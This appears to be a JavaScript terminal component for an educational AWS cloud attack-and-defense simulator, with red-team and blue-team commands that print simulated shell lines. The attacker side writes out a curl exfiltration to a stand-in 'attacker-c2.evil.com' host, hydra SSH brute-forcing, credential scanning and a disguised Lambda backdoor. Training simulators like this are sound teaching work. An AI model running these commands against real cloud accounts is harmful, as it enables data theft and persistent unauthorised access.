// ==========================================
// TERMINAL EMULATOR COMPONENT
// ==========================================
// Interactive terminal for attacker and defender commands

class Terminal {
    constructor(containerId, type = 'attacker') {
        this.container = document.getElementById(containerId);
        this.type = type; // 'attacker' or 'defender'
        this.history = [];
        this.historyIndex = -1;
        this.currentLine = '';
        this.commandQueue = [];

        this.init();
    }

    init() {
        this.container.innerHTML = `
            <div class="terminal-header">
                <span class="terminal-title">${this.type === 'attacker' ? '🔴 Red Team Terminal' : '🔵 Blue Team Terminal'}</span>
                <div class="terminal-controls">
                    <span class="terminal-btn">─</span>
                    <span class="terminal-btn">□</span>
                    <span class="terminal-btn">✕</span>
                </div>
            </div>
            <div class="terminal-body" id="${this.type}-terminal-body">
                <div class="terminal-output" id="${this.type}-output"></div>
                <div class="terminal-input-line">
                    <span class="terminal-prompt">${this.getPrompt()}</span>
                    <input type="text" class="terminal-input" id="${this.type}-input" autocomplete="off" spellcheck="false">
                </div>
            </div>
        `;

        this.output = document.getElementById(`${this.type}-output`);
        this.input = document.getElementById(`${this.type}-input`);

        this.setupEventListeners();
        this.printWelcome();
    }

    getPrompt() {
        if (this.type === 'attacker') {
            return '<span class="prompt-red">attacker@kali</span>:<span class="prompt-path">~</span>$ ';
        } else {
            return '<span class="prompt-blue">defender@aws</span>:<span class="prompt-path">~</span>$ ';
        }
    }

    setupEventListeners() {
        this.input.addEventListener('keydown', (e) => {
            if (e.key === 'Enter') {
                const command = this.input.value.trim();
                if (command) {
                    this.executeCommand(command);
                    this.history.push(command);
                    this.historyIndex = this.history.length;
                }
                this.input.value = '';
            } else if (e.key === 'ArrowUp') {
                e.preventDefault();
                if (this.historyIndex > 0) {
                    this.historyIndex--;
                    this.input.value = this.history[this.historyIndex];
                }
            } else if (e.key === 'ArrowDown') {
                e.preventDefault();
                if (this.historyIndex < this.history.length - 1) {
                    this.historyIndex++;
                    this.input.value = this.history[this.historyIndex];
                } else {
                    this.historyIndex = this.history.length;
                    this.input.value = '';
                }
            } else if (e.key === 'Tab') {
                e.preventDefault();
                this.autocomplete();
            }
        });

        // Focus input when clicking anywhere in terminal
        this.container.addEventListener('click', () => {
            this.input.focus();
        });
    }

    printWelcome() {
        if (this.type === 'attacker') {
            this.print(`
╔═══════════════════════════════════════════════════════╗
║  AWS Cloud Attack Simulator - Red Team Terminal      ║
║  Type 'help' for available commands                  ║
╚═══════════════════════════════════════════════════════╝
`, 'welcome');
        } else {
            this.print(`
╔═══════════════════════════════════════════════════════╗
║  AWS Cloud Attack Simulator - Blue Team Terminal     ║
║  Type 'help' for available defense commands          ║
╚═══════════════════════════════════════════════════════╝
`, 'welcome');
        }
    }

    print(text, className = '') {
        const line = document.createElement('div');
        line.className = `terminal-line ${className}`;
        line.innerHTML = text;
        this.output.appendChild(line);
        this.scrollToBottom();
    }

    printCommand(command) {
        const line = document.createElement('div');
        line.className = 'terminal-line';
        line.innerHTML = `${this.getPrompt()}${this.escapeHtml(command)}`;
        this.output.appendChild(line);
        this.scrollToBottom();
    }

    async executeCommand(command) {
        this.printCommand(command);

        // Parse command
        const parts = command.split(' ');
        const cmd = parts[0];
        const args = parts.slice(1);

        // Execute based on terminal type
        if (this.type === 'attacker') {
            await this.executeAttackerCommand(cmd, args);
        } else {
            await this.executeDefenderCommand(cmd, args);
        }
    }

    async executeAttackerCommand(cmd, args) {
        switch (cmd) {
            case 'help':
                this.print(`
<span class="text-cyan">Available Red Team Commands:</span>
  scan-git              - Scan GitHub for exposed credentials
  enum-iam              - Enumerate IAM permissions
  enum-s3               - Enumerate S3 buckets
  access-s3 [bucket]    - Access S3 bucket
  exfil [bucket] [key]  - Exfiltrate data from S3
  deploy-backdoor       - Deploy Lambda backdoor
  create-key [user]     - Create access key for user
  exploit-ssh [id]      - Exploit SSH access to EC2
  status                - Show attack status
  clear                 - Clear terminal
`, 'help');
                break;

            case 'scan-git':
                await this.simulateCommand('git clone https://github.com/target/repo.git');
                await this.simulateCommand('truffleHog --regex --entropy=True repo/');
                // Trigger actual exploit
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'scanGit' }
                }));
                break;

            case 'enum-iam':
                await this.simulateCommand('aws iam list-users');
                await this.simulateCommand('aws iam list-roles');
                await this.simulateCommand('aws iam list-policies');
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'enumIAM' }
                }));
                break;

            case 'enum-s3':
                await this.simulateCommand('aws s3 ls');
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'enumS3' }
                }));
                break;

            case 'access-s3':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: Bucket name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws s3 ls s3://${args[0]}`);
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'accessS3', bucket: args[0] }
                }));
                break;

            case 'exfil':
                if (!args[0] || !args[1]) {
                    this.print('<span class="text-red">Error: Bucket and key required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws s3 cp s3://${args[0]}/${args[1]} ./`);
                await this.simulateCommand(`curl -X POST https://attacker-c2.evil.com/exfil -d @${args[1]}`);
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'exfil', bucket: args[0], key: args[1] }
                }));
                break;

            case 'deploy-backdoor':
                await this.simulateCommand('zip function.zip backdoor.js');
                await this.simulateCommand('aws lambda create-function --function-name system-health-check ...');
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'deployBackdoor' }
                }));
                break;

            case 'create-key':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: User name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws iam create-access-key --user-name ${args[0]}`);
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'createKey', user: args[0] }
                }));
                break;

            case 'exploit-ssh':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: Instance ID required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`nmap -p 22 ${args[0]}`);
                await this.simulateCommand(`hydra -L users.txt -P passwords.txt ssh://${args[0]}`);
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'exploitSSH', instance: args[0] }
                }));
                break;

            case 'status':
                window.dispatchEvent(new CustomEvent('exploit', {
                    detail: { action: 'status' }
                }));
                break;

            case 'clear':
                this.output.innerHTML = '';
                this.printWelcome();
                break;

            default:
                this.print(`<span class="text-red">Command not found: ${cmd}</span>`, 'error');
                this.print('Type <span class="text-cyan">help</span> for available commands');
        }
    }

    async executeDefenderCommand(cmd, args) {
        switch (cmd) {
            case 'help':
                this.print(`
<span class="text-cyan">Available Blue Team Commands:</span>
  rotate-creds [user]       - Rotate IAM credentials
  enable-mfa [user]         - Enable MFA for user
  least-privilege [user]    - Apply least privilege
  block-s3-public [bucket]  - Block S3 public access
  encrypt-s3 [bucket]       - Enable S3 encryption
  restrict-sg [sg-id]       - Restrict security group
  enable-flow-logs          - Enable VPC flow logs
  remove-lambda [name]      - Remove Lambda function
  analyze-cloudtrail        - Analyze CloudTrail logs
  review-guardduty          - Review GuardDuty findings
  auto-response             - Automated incident response
  status                    - Show defense status
  clear                     - Clear terminal
`, 'help');
                break;

            case 'rotate-creds':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: User name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws iam delete-access-key --user-name ${args[0]} --access-key-id AKIA...`);
                await this.simulateCommand(`aws iam create-access-key --user-name ${args[0]}`);
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'rotateCreds', user: args[0] }
                }));
                break;

            case 'enable-mfa':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: User name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws iam enable-mfa-device --user-name ${args[0]} ...`);
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'enableMFA', user: args[0] }
                }));
                break;

            case 'least-privilege':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: User name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws iam detach-user-policy --user-name ${args[0]} --policy-arn arn:aws:iam::aws:policy/PowerUserAccess`);
                await this.simulateCommand(`aws iam attach-user-policy --user-name ${args[0]} --policy-arn arn:aws:iam::aws:policy/ReadOnlyAccess`);
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'leastPrivilege', user: args[0] }
                }));
                break;

            case 'block-s3-public':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: Bucket name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws s3api put-public-access-block --bucket ${args[0]} --public-access-block-configuration "BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true"`);
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'blockS3Public', bucket: args[0] }
                }));
                break;

            case 'encrypt-s3':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: Bucket name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws s3api put-bucket-encryption --bucket ${args[0]} --server-side-encryption-configuration ...`);
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'encryptS3', bucket: args[0] }
                }));
                break;

            case 'restrict-sg':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: Security group ID required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws ec2 revoke-security-group-ingress --group-id ${args[0]} --protocol tcp --port 22 --cidr 0.0.0.0/0`);
                await this.simulateCommand(`aws ec2 authorize-security-group-ingress --group-id ${args[0]} --protocol tcp --port 22 --cidr 10.0.0.0/8`);
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'restrictSG', sgId: args[0] }
                }));
                break;

            case 'enable-flow-logs':
                await this.simulateCommand('aws ec2 create-flow-logs --resource-type VPC --resource-ids vpc-0123456789 ...');
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'enableFlowLogs' }
                }));
                break;

            case 'remove-lambda':
                if (!args[0]) {
                    this.print('<span class="text-red">Error: Function name required</span>', 'error');
                    return;
                }
                await this.simulateCommand(`aws lambda delete-function --function-name ${args[0]}`);
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'removeLambda', name: args[0] }
                }));
                break;

            case 'analyze-cloudtrail':
                await this.simulateCommand('aws cloudtrail lookup-events --max-results 100');
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'analyzeCloudTrail' }
                }));
                break;

            case 'review-guardduty':
                await this.simulateCommand('aws guardduty list-findings --detector-id ...');
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'reviewGuardDuty' }
                }));
                break;

            case 'auto-response':
                await this.simulateCommand('Initiating automated incident response...');
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'autoResponse' }
                }));
                break;

            case 'status':
                window.dispatchEvent(new CustomEvent('defense', {
                    detail: { action: 'status' }
                }));
                break;

            case 'clear':
                this.output.innerHTML = '';
                this.printWelcome();
                break;

            default:
                this.print(`<span class="text-red">Command not found: ${cmd}</span>`, 'error');
                this.print('Type <span class="text-cyan">help</span> for available commands');
        }
    }

    async simulateCommand(command) {
        return new Promise(resolve => {
            setTimeout(() => {
                this.print(`<span class="text-dim">${command}</span>`, 'simulated');
                resolve();
            }, 300);
        });
    }

    autocomplete() {
        const value = this.input.value;
        const commands = this.type === 'attacker'
            ? ['scan-git', 'enum-iam', 'enum-s3', 'access-s3', 'exfil', 'deploy-backdoor', 'create-key', 'exploit-ssh', 'status', 'clear', 'help']
            : ['rotate-creds', 'enable-mfa', 'least-privilege', 'block-s3-public', 'encrypt-s3', 'restrict-sg', 'enable-flow-logs', 'remove-lambda', 'analyze-cloudtrail', 'review-guardduty', 'auto-response', 'status', 'clear', 'help'];

        const matches = commands.filter(cmd => cmd.startsWith(value));
        if (matches.length === 1) {
            this.input.value = matches[0];
        }
    }

    scrollToBottom() {
        this.output.scrollTop = this.output.scrollHeight;
    }

    escapeHtml(text) {
        const div = document.createElement('div');
        div.textContent = text;
        return div.innerHTML;
    }

    focus() {
        this.input.focus();
    }
}
